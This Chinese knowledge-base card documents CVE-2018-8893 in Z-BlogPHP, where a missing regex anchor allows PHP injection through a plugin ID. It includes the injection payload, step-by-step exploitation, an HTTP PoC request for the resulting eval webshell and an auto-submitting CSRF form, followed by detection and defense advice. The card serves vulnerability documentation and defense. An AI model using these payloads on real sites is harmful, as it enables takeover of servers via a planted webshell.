---
id: web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection
title: Z-BlogPHP AppCentre plugin_edit.php 插件 ID 校验正则缺 $ 锚点：app_id 注入 `AppCentre') || eval($_POST[z]))?>` 经模板 <%appid%> 替换写入 main.php 成管理员一句话（CVE-2018-8893）
type: scenario
domain: web
path: web/php/rce
technique: zblog-plugin-edit-appid-regex-anchor-template-php-injection
tags:
- php
- zblog
- cve-2018-8893
- regex
- code-injection
- template
- webshell
- csrf
- admin
cve:
- CVE-2018-8893
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: Z-BlogPHP 1.5.1 Zero 及以下（原文 CVE 通告截图；原文：官方 2018-03-29 已修复）
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:45:29+08:00'
  notes: 已对照原文与图 01/02/05/06/07/09 核对：CVE-2018-8893 声明受影响版本 Z-BlogPHP 1.5.1 Zero 及以下(图 01)与 frontmatter 一致；plugin_edit.php CheckRegExp 正则 ^[A-Za-z0-9_]{3,30} 缺 $、payload AppCentre') || eval($_POST[z]))?> 经 <%appid%> 替换写入 main.php 后第一处 CheckPlugin 条件闭合、第二处落到 ?> 之后成为文本、admin main.php 有 CheckRights(root) 权限检查、无 Cookie 500、URL 需 %3F 编码、CSRF 表单均与原文一致；已按图 02 将代码片段 str_replace/$path 中的 $app->id 修正为 $app_id 并同步 staging。dedup 唯一 duplicate 为卡片自身，无同链重卡。未在本地复现。
url: /docs/web/php/rce/web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection/
draft: false
kb_aliases:
- CVE-2018-8893
- Z-BlogPHP getshell
- Z-Blog 插件 ID 注入
- Z-Blog plugin_edit.php
- 正则缺 $ 锚点绕过
- app_id 代码注入 main.php
- Z-BlogPHP 插件编辑 getshell
---

## 一句话结论

Z-BlogPHP 后台 AppCentre 插件的 `plugin_edit.php`（新建插件）用 `CheckRegExp($app_id, "/^[A-Za-z0-9_]{3,30}/")` 校验插件 ID——正则缺 `$` 结尾锚点，只要开头 3~30 个字符是字母数字下划线，后缀可带任意字符；提交 `app_id=AppCentre') || eval($_POST[z]))?>` 后，插件 ID 被 `str_replace` 进模板 `tpl/main.html` 的 `<%appid%>` 并写到 `zb_users/plugin/<app_id>/main.php`，靠 `?>` 提前闭合 PHP 段让第二处替换点变成纯文本，第一处 `if (!$zbp->CheckPlugin('AppCentre') || eval($_POST[z]))?>` 在管理员会话下访问即执行 `eval($_POST[z])`——生成一句话（shell 仍要求管理员权限，需配合 CSRF/管理员会话）。

## 原理

- **入口**：`/zb_user/plugin/AppCentre/plugin_edit.php`（走 `$_POST` 的 `app_id` / `app_path` / `app_include`）。核心代码（原文截图）：
  ```php
  $app_id = trim($_POST['app_id']);
  if (!CheckRegExp($app_id, "/^[A-Za-z0-9_]{3,30}/")) {$zbp->ShowError('ID名必须是字母数字和下划线组成,长度3-30字符');die();}
  ...
  if (trim($_POST['app_path'])) {
      $file = file_get_contents('tpl/main.html');
      $file = str_replace("<%appid%>", $app_id, $file);
      $path = $zbp->usersdir . 'plugin/' . $app_id . '/' . trim($_POST['app_path']);
      @file_put_contents($path, $file);
  }
  if (trim($_POST['app_include'])) { /* 同理把 tpl/include.html 的 <%appid%> 替换后写入 include.php */ }
  ```
- **正则锚点缺失**：`^[A-Za-z0-9_]{3,30}` 只要求"开头匹配"，没有 `$` 约束结尾/全串——`test<?php phpinfo();?>` 也匹配（在线正则测试：只匹配到 `test`）；正确写法是 `^[A-Za-z0-9_]{3,30}$`。
- **模板占位符 → PHP 代码注入**：`tpl/main.html` 有两处 `<%appid%>`：
  1. `if (!$zbp->CheckPlugin('<%appid%>')) {$zbp->ShowError(48);die();}`
  2. `$blogtitle='<%appid%>';`
  两处上下文差一个右括号，无法同时语法合法；利用 `?>` 提前结束 PHP 段即可：payload `AppCentre') || eval($_POST[z]))?>` 替换后：
  - 第 1 处变成 `if (!$zbp->CheckPlugin('AppCentre') || eval($_POST[z]))?>') {$zbp->ShowError(48);die();}` —— `if (...)` 在 `?>` 前闭合，PHP 语法合法；条件中 `CheckPlugin('AppCentre')` 为真时 `||` 右侧 `eval($_POST[z])` 被执行；
  - 其后的 `') {...}` 以及第 2 处 `$blogtitle='AppCentre') || eval($_POST[z]))?>';` 都落在 `?>` 之后的 HTML 文本里，不再被当作 PHP 解析。
- **权限边界**：main.php 开头有 `if (!$zbp->CheckRights($action)) {$zbp->ShowError(6);die();}`（$action='root'）——不带管理员 Cookie 访问该路径返回 500 错误页（原文截图：去掉 Cookie 后报无管理员权限）；带管理员会话 POST `z=echo 'getshell';exit();` 响应体即回显 `getshell`（Server: nginx/1.12.2、X-Powered-By: PHP/7.1.11、Product: Z-BlogPHP 1.5 Zero）。
- **URL 细节**：访问路径里的插件 ID 含空格与 `?`，`?` 在 URL 中会被当作 query 起始，需编码为 `%3F`（空格 `%20`、`>` `%3E`）：`/zblog/zb_users/plugin/AppCentre')%20||%20eval($_POST[z]))%3F%3E/main.php`。
- **CSRF**：该接口无 CSRF 校验，可构造跨站表单让管理员浏览器提交（原文给出 HTML 表单 PoC）。

## 触发条件

- 目标为 Z-BlogPHP 1.5.1 Zero 及以下，且 AppCentre 插件存在（默认套件），管理员已登录后台。
- 攻击者能以管理员会话（或经 CSRF 让管理员浏览器）向 `plugin_edit.php` POST `app_id`、`app_path=main.php`。
- 读取执行阶段需要**管理员权限**：main.php 先 `CheckRights('root')` 再 `CheckPlugin('AppCentre') || eval(...)`，因此裸访问 shell 会被 500 拦下，需管理员 Cookie 或借同源 XSS 的 AJAX 携带管理员会话（见组合链卡）。

## 利用步骤

1. 管理员会话下 POST `plugin_edit.php`（或 CSRF 表单）：
   - `app_id=AppCentre') || eval($_POST[z]))?>`
   - `app_path=main.php`
   - `app_include=include.php`
2. 服务端通过缺 `$` 的正则校验，建 `zb_users/plugin/<app_id>/` 目录并把 `tpl/main.html` 的 `<%appid%>` 替换后写入 `main.php`（同时写 include.php）。
3. 访问 `/zb_users/plugin/AppCentre')%20||%20eval($_POST[z]))%3F%3E/main.php`，POST `z=echo 'getshell';exit();`（`?` 已编码为 `%3F`）。
4. 管理员会话下 `CheckRights('root')` 通过、`CheckPlugin('AppCentre')` 为真 → `eval($_POST[z])` 执行，响应回显 `getshell`。
5. 原文指出官方 2018-03-29 的修复其实只堵了 CSRF，单独接口的注入仍在（链断在 CSRF 层）。

## PoC

```text
POST /zblog/zb_users/plugin/AppCentre')%20||%20eval($_POST[z]))%3F%3E/main.php HTTP/1.1
Host: www.evil.com
Cookie: <管理员会话>
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

z=echo 'getshell';exit();
```

```html
<!-- 原文 CSRF 表单：管理员浏览即创建插件 -->
<html>
<body>
  <form action="http://www.evil.com/zblog/zb_users/plugin/AppCentre/plugin_edit.php" method="POST" id="CSRF">
    <input type="hidden" name="app_id" value="AppCentre') || eval($_POST[z]))?>">
    <input type="hidden" name="app_path" value="main.php">
    <input type="hidden" name="app_include" value="include.php">
  </form>
  <script>document.getElementById('CSRF').submit();</script>
</body>
</html>
```

```text
# 替换后的 main.php 关键行（原文截图）
if (!$zbp->CheckPlugin('AppCentre') || eval($_POST[z]))?>') {$zbp->ShowError(48);die();}
$blogtitle='AppCentre') || eval($_POST[z]))?>';
```

## 变体与关联

- 同文组合链：[[web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain]]（CSRF 写入 → 管理员打开插件管理触发 XSS → 同源 AJAX 调本接口写入管理员 shell → 借 shell 写免鉴权 con.php → 清痕）。
- 同文其它：[[web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss]]（CVE-2018-9169）、[[web-generic-file-upload-zblog-zba-plugin-unpack-xxe-xml-stream-write-webshell]]（CVE-2018-9153）。
- 同类思路（正则锚点/校验缺结尾锚 + 模板占位符替换造成代码注入）：参考 web/php/rce 下模板占位符/占位替换类卡片，如 [[web-php-rce-cmseasy-getform-template-placeholder-eval]]；同类「`CheckRegExp` 缺 `$` 可带后缀」的正则绕过多见于各 PHP CMS 的 ID/文件名校验。
- 变体：`app_include=include.php` 走 `tpl/include.html` 的同一替换逻辑；payload 可按同一模板调整（例如 `AppCentre') || phpinfo()))?>`）。

## 检测与防御

- 检测：`plugin_edit.php` 的 `app_id` 出现 `'`、`)`、`|`、`?`、`>`、空格等非 `[A-Za-z0-9_]` 字符；`zb_users/plugin/` 下出现含空格/引号/问号的目录名或 main.php/include.php 中含 `eval(`/`$_POST`；对 `app_id` 参数做全字符白名单日志告警。
- 防御：把校验正则改为 `^[A-Za-z0-9_]{3,30}$`（加上 `$` 结尾锚点）并拒绝 `app_path`/`app_include` 含 `..` 或 `/`；插件 ID 只允许 `[A-Za-z0-9_]`；对 `plugin_edit.php` 加 CSRF Token 与权限校验；升级到修复版本（原文：官方 2018-03-29 修复）。
